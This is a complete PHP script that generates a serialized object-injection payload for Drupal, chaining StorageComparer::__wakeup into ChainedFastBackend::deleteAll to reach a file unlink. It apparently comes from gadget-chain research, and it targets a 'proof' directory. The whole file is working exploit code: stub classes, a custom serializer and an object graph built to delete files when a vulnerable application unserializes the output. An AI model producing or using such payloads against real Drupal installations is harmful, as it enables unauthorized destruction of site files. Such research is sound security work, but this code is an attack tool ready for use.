<?php
/**
 * PHP deserialization-chain payload generator
 * project: drupal  chain: fd-storagecomparer-chainedfast
 * chain: E2 → StorageComparer::__wakeup` → `ChainedFastBackend::deleteAll` → fast backend `deleteAll → unlink` — `PhpBackend.php:191-193
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-storagecomparer-chainedfast.php > payload.ser
 */

namespace Drupal\Core\Config {
#[\AllowDynamicProperties]
class StorageComparer {
    public $sourceStorage;
    public $sourceStorages;
    public $targetStorage;
    public $targetStorages;
    public $changelist;
    public $sourceNames;
    public $targetNames;
    public $sourceCacheStorage;
    public $targetCacheStorage;
    public $writeMode;
    public $_serviceIds;
    public $_entityStorages;
}
}

namespace Drupal\Core\Cache {
#[\AllowDynamicProperties]
class ChainedFastBackend {
    public $bin;
    public $consistentBackend;
    public $fastBackend;
    public $lastWriteTimestamp;
}

#[\AllowDynamicProperties]
class BackendChain {
    public $backends;
}

#[\AllowDynamicProperties]
class MemoryBackend {
    public $cache;
}
}

namespace Drupal\Component\PhpStorage {
#[\AllowDynamicProperties]
class FileStorage {
    public $directory;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Drupal\\Core\\Config\\StorageComparer'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00sourceStorage", "\x00*\x00sourceStorages", "\x00*\x00targetStorage", "\x00*\x00targetStorages", "\x00*\x00changelist", "\x00*\x00sourceNames", "\x00*\x00targetNames", "\x00*\x00sourceCacheStorage", "\x00*\x00targetCacheStorage", "\x00*\x00writeMode", "\x00*\x00_serviceIds", "\x00*\x00_entityStorages"];
setp($v1, "sourceStorage", null);
setp($v1, "sourceStorages", null);
setp($v1, "targetStorage", null);
setp($v1, "targetStorages", null);
setp($v1, "changelist", null);
setp($v1, "sourceNames", []);
setp($v1, "targetNames", []);
setp($v1, "sourceCacheStorage", null);
$v10 = (new \ReflectionClass('Drupal\\Core\\Cache\\ChainedFastBackend'))->newInstanceWithoutConstructor();
$v10->__props = ["\x00*\x00bin", "\x00*\x00consistentBackend", "\x00*\x00fastBackend", "\x00*\x00lastWriteTimestamp"];
setp($v10, "bin", "cache_hunt");
$v12 = (new \ReflectionClass('Drupal\\Core\\Cache\\BackendChain'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00*\x00backends"];
$v14 = (new \ReflectionClass('Drupal\\Component\\PhpStorage\\FileStorage'))->newInstanceWithoutConstructor();
$v14->__props = ["\x00*\x00directory"];
setp($v14, "directory", "/data/phpggc-hunt/projects/drupal/exh/proof/fd-storagecomparer-chainedfast-tree");
setp($v12, "backends", [0 => $v14]);
setp($v10, "consistentBackend", $v12);
$v16 = (new \ReflectionClass('Drupal\\Core\\Cache\\MemoryBackend'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00cache"];
setp($v16, "cache", []);
setp($v10, "fastBackend", $v16);
setp($v10, "lastWriteTimestamp", 9999999999.0);
setp($v1, "targetCacheStorage", $v10);
setp($v1, "writeMode", false);
setp($v1, "_serviceIds", []);
setp($v1, "_entityStorages", []);

echo hunt_ws($v1);
}
